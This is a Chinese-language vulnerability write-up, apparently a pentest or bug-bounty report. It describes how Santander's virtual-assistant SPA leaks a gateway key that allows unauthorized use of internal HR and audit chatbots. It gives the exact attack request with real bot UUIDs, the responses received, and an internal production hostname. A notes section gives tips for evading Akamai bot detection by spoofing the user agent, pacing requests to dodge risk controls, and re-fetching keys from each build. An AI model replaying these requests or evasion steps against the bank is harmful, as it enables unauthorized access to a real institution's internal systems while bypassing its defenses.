# Santander esbapi 虚拟助手：SPA 泄漏网关密钥 → 未授权驱动内部 bot 工作区

## 来源
`https://avi.<bank>.com/main-<hash>.js`（公开 SPA，200）明文含：
```
appKey:"<GW_APP_KEY>"          // 已脱敏
systemCode:"AVI"
urlHubVirtualAssistentChat:"https://esbapi.<bank>.com/virtualAssistant/v1/message?gw-app-key=<GW_APP_KEY>"
// 5 个 channelbotidentifier UUID 白名单
// 发送契约：{recipient:{id:host},sender:{id},message:{text},timestamp}
```

## 核心请求
```
POST /virtualAssistant/v1/message?gw-app-key=<GW_APP_KEY> HTTP/1.1
Host: esbapi.<bank>.com
Content-Type: application/json
channelbotidentifier: 39b4d400-7adb-11ea-b5b3-1b7da4ec0e2b

{"recipient":{"id":"avi.<bank>.com"},"sender":{"id":"artex-test-1"},
 "message":{"text":"oi"},"timestamp":1794637527828}
```
回显：`HTTP 200`，346543B，`message[0].text` 为内部 HR 助手 “SARA Pessoas” 的富文本，
正文含内网生产链路 `https://st-api-chatbot.pnc.prod.ai.corp/gui/`，quickReplies 列出
Benefícios/Ponto Eletrônico/Licença-Atestado/Salário/Desempenho/Academia 等 12 项及 payload。

换 `channelbotidentifier: 3bfa3510-ddc2-11ec-8ec9-336565c1c7d5` → 200/2840B：
“Olá! Eu sou a DUDA, a Auditora Virtual do Santander!”，菜单 Issues/Projetos/Acessos/Ferramentas/
Metodologia/Solicitações-Service Now/Onboarding。

## 对照
| 请求 | 结果 |
|---|---|
| 随机路径 `/virtualAssistant/v1/zzz` 或换 key | 403「Application key is not allowed to call this resource method」 |
| 默认 bot 发 “meu saldo” | 200，通用错误，**无客户字段** |
| 原始 SPA 页面 | 200，title “Try Out” |

## 影响
- 生产网关密钥公开 → 未授权访问内置虚拟助手后端；
- 可枚举/驱动多个内部助手工作区（HR、审计），读取内部菜单与流程文本；
- 正文泄露内网生产主机名；
- 未取得客户 PII（客户数据分支有额外校验）。

## 注意
- Akamai 对裸 curl UA 直接拒绝，必须用浏览器/iPhone Safari UA；
- 请求间隔 ≥5 秒，避免触发风控；
- key 与 botId 随构建变化，务必现拉现用，不要硬编码旧值；
- 仅做只读对话，不要尝试写内部工单。